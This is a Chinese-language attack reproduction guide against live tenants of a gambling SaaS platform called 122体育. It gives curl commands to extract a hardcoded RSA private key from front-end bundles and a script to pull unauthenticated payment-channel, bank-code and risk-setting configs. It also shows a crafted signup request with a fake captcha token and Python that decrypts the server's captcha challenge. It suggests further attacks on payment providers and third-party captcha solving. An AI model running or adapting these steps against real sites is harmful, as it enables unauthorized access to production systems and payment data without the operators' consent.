# 122体育 SaaS 前端 bundle 硬编码 RSA 私钥 + 未授权支付通道配置

## 1. 结论摘要

- 公共前端 JS 里硬编码了 **服务端 RSA 私钥（PKCS#1 PEM）**，与同模块里的公钥配对，并被 `JSEncrypt` 实际调用于解密。
- 任意未认证访客可下载该 bundle ⇒ 加密体系（"只能服务端解"的假设）失效。
- 同一主机 `/api/config/*` 全部零鉴权，泄露支付通道全图。
- 已在两个独立实例上复核：一处是 1024-bit 请求加密密钥对，一处是 2048-bit 身份流程私钥；后者已实证可解开服务端下发的 20003 挑战（见 §7）。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 目标 | 122体育 系多租户 SaaS 前台（本例 v5.6.9.7，tenant=cn258） |
| 凭证 | 不需要，静态资源即可 |
| 网络 | 直连；有本地代理时所有 curl 必须 `--noproxy '*'` |
| 工具 | curl + python3（pycryptodome，用于离线解密） |

## 3. 复现步骤

### 3.1 抓前端 bundle

```bash
# 1) 从首页 HTML 拿真实 chunk 名（文件名带构建号+hash，各实例不同）
curl -sS --noproxy '*' "https://<HOST>/" -o index.html
grep -oE '/js/[A-Za-z0-9_.-]+\.js' index.html | sort -u

# 2) 取可疑 chunk（本例为 69022 号模块 chunk）
curl -sS --noproxy '*' -D hdr.txt \
  "https://<HOST>/js/69022.1793166461182.50172ef4.js" -o c.js
# 期望：HTTP/2 200，Content-Length ~306682
```

### 3.2 定位硬编码私钥

```bash
grep -oE -- '-----BEGIN RSA PRIVATE KEY-----' c.js
grep -oE 'BEGIN.{0,200}' c.js      # 看 PEM 上下文与转义写法
```

命中形态（示例，密钥本体已脱敏）：

```js
const h='MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDYRtYL...';   // 公钥 (base64 SPKI)
j='-----BEGIN RSA PRIVATE KEY-----\\nMIIEowIBAAKCAQEAu8m0qKPSO9P0bQbq...'
 '...-----END RSA PRIVATE KEY-----';                            // 私钥 PEM
async function k(q,s=j){ v['setPrivateKey'](s); const w=v['decrypt'](q); ... }
```

### 3.3 真伪判据（必须两证同时成立）

1. **可解析**：私钥 PEM / 公钥 base64 能被标准库导入
   ```bash
   python3 - <<'PY'
   from Crypto.PublicKey import RSA
   k = RSA.import_key(open('priv.pem').read())        # 私钥
   print(k.size_in_bits(), k.e)                        # 本例 1024 65537
   PY
   ```
2. **在用法里**：bundle 中存在 `setPrivateKey(<该私钥>)` 且随后 `decrypt(<密文>)` 的真实调用链（见上 `k()`）。

只有证书/公钥、没有私钥 → 只是无害常量；只有一段 PEM 字符串、无调用点 → 可能是示例文本，需再找实际 decrypt 路径。

### 3.4 未授权配置接口（同一主机，零 Cookie）

| 接口 | 实测返回 | 内容 |
|---|---|---|
| `GET /api/config/virtual_currency` | 200 `{"code":0,"message":"操作成功","data":[...]}` | **23 条**通道：`USDT`（alias=null，exchangeRate=6.73，protocol=["TRC20"]）+ 22 个四方支付品牌（CBiPay/KDouPay/GoPay/OKPAY/50pay/988Pay/808pay/IPay/NoPay/BoBiPay/JDpay/365Pay/ToPay/234Pay/588Pay/ABpay/HongDouPay/WanBiPay/FPay/QSpay/24Coin/QTPay） |
| `GET /api/config/bank` | 200 | **97 条**「银行名 ↔ 清算行号」映射（如 富滇银行→242） |
| `GET /api/config/system` | 200 | 资金/风控开关：`isVirtualOpen=1`、`isDirectOpen=1`、`yubaoEnable=true`、`enableP2PWallet=false`、`openP2p=0`、`enableGeetest=false`、`isOpenProxy=1`、`customerUrl` 等 |

```bash
for p in virtual_currency bank system; do
  curl -sS --noproxy '*' -o "cfg_$p.json" -w "$p -> %{http_code} %{size_download}B\n" \
    "https://<HOST>/api/config/$p"
done
```

判据：200 且 `code:0` 且 `data` 为数组/对象；若返回 401/403 或 SPA 兜底 HTML（首字节 `<`）则本条不成立。

## 4. 影响与边界

- **已证实**：支付通道品牌全集、USDT 结算汇率、银行渠道码表、资金功能开关；私钥可离线解密该公钥加密的下行数据（会话密钥、校验签名、验证码挑战等），并可构造被服务端接受的加密请求。
- **未拿到**（不要夸大）：渠道商户号、商户签名密钥/API Key。要拿需继续打通道方或后台接口。
- 同类站点若为同一构建，私钥可能复用，但**必须逐站从各自 bundle 现取验证**，不要跨站直接套用。

## 5. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 404 或返回 SPA 外壳 HTML | chunk 名猜错：回首页 HTML/主 bundle 取真实文件名 |
| `grep BEGIN RSA PRIVATE KEY` 无输出 | 私钥被拆分拼接或转义（`\x0a`/`\n`）：先做 JS 字符串还原再 grep |
| PEM 解析失败 | 复制时丢了换行或混入 `\x20` 转义：按 JS 运行时字符串还原后落盘 |
| 配置接口 200 但 body 是 HTML | 路由不存在被 SPA 兜底；先确认 `/api/config/` 前缀 |
| 拿到的是代理页假 200 | 加 `--noproxy '*'` 直连 |
| 离线解密报 `ValueError: Incorrect padding` 或得到哨兵值 | 用错密钥（2048-bit 私钥 vs 1024-bit 公钥）、密文不是 data 字段原样 base64、或该实例密钥已轮换——必须从本站 bundle 现取 |

## 6. 判定为"真漏洞"的三条硬条件

1. 私钥可被标准 RSA 解析器导入（非示例/非残缺）；
2. bundle 内存在 `setPrivateKey(私钥)+decrypt()` 的实际调用点；
3. 同时能零凭证取到业务配置接口（证明该前端就是生产前台，不是测试残留）。

> 补强条件（最强）：能用该私钥把服务端下发的密文解成有业务含义的明文（见 §7）。

## 7. 追加实证：用 bundle 内私钥离线解密服务端 20003 挑战（2026-11-09）

**实例**：前端 SPA `https://<SPA_HOST>`，API `https://<API_HOST>`（gameplat v5.6.9.7，`client-type: web`）。
**bundle**：`/js/31645.<build>.<hash>.js`，模块 `0xd4e` 同时下发：

- 1024-bit 公钥 `MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDYRtYL...`（用于请求体 `password` / `Xign` 加密）
- **2048-bit 私钥** `-----BEGIN RSA PRIVATE KEY----- MIIEowIBAAKCAQEAu8m0qKPSO9P0bQbqIP6mpKH...`（用于解密服务端下发数据）

### 7.1 触发服务端下发挑战（未过极验）

```http
POST /api/auth/v2/signup HTTP/1.1
Host: <API_HOST>
Content-Type: application/x-www-form-urlencoded
timestamp: <ms>
sign: <16hex>
version: 5.6.9.7
client-type: web
device-id: <32hex>
Xign: <base64(RSA1024(秒))>

username=u<rand>&password=<base64(RSA1024(pwd))>&dialCode=86&geeToken=FAKE
```

回显：

```json
HTTP/1.1 200 OK
{"code":20003,"data":"<344B base64>","succeed":false}
```

- `Xign` = 用 1024-bit 公钥对当前秒做 RSA/PKCS#1 v1.5 加密后 base64；`password` 同理。
- 指纹类头（timestamp/sign/version/client-type/device-id）缺失或格式错时可能直接 4xx，先保证与前端一致。

### 7.2 离线解密

```python
from base64 import b64decode
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5

key = RSA.import_key(open('priv.pem').read())   # 2048-bit，来自 bundle
raw = b64decode(data)                            # 响应的 data 字段原文
print(PKCS1_v1_5.new(key).decrypt(raw, b'!'))    # 第二参为填充失败时的哨兵
```

回显：

```
b'3eb3e8b44eb91c0cac53dc2ba89f6bce'
```

即极验4 的 `captcha_id`。同一函数与同一私钥亦用于解密 `code=20006` 响应里的 **GeeGuard appId**。

### 7.3 判据与边界

- **判据**：`20003/20006` 的 `data` 为纯 base64、长度 ≈344B（2048-bit 密文块）；用 2048-bit 私钥 PKCS1_v1_5 解出 32 位 hex（captcha_id）或纯文本 appId → 成立。解出哨兵 `b'!'` 表示填充失败（密钥/密文对不上）。
- **边界**：这只证明服务端挑战数据的"加密"对任何访客都不构成防护，可离线还原 captcha_id / GeeGuard appId；**不等于绕过极验**——后续仍需真实 token（第三方打码、真实浏览器过验证、或复用已签发的有效 token）。20003 门禁本身不会因解密而消失。
- 私钥与 §1 主实例同源复用（同 module `0xd4e`、同密钥前缀），但每个租户域名的 bundle 仍须单独取验。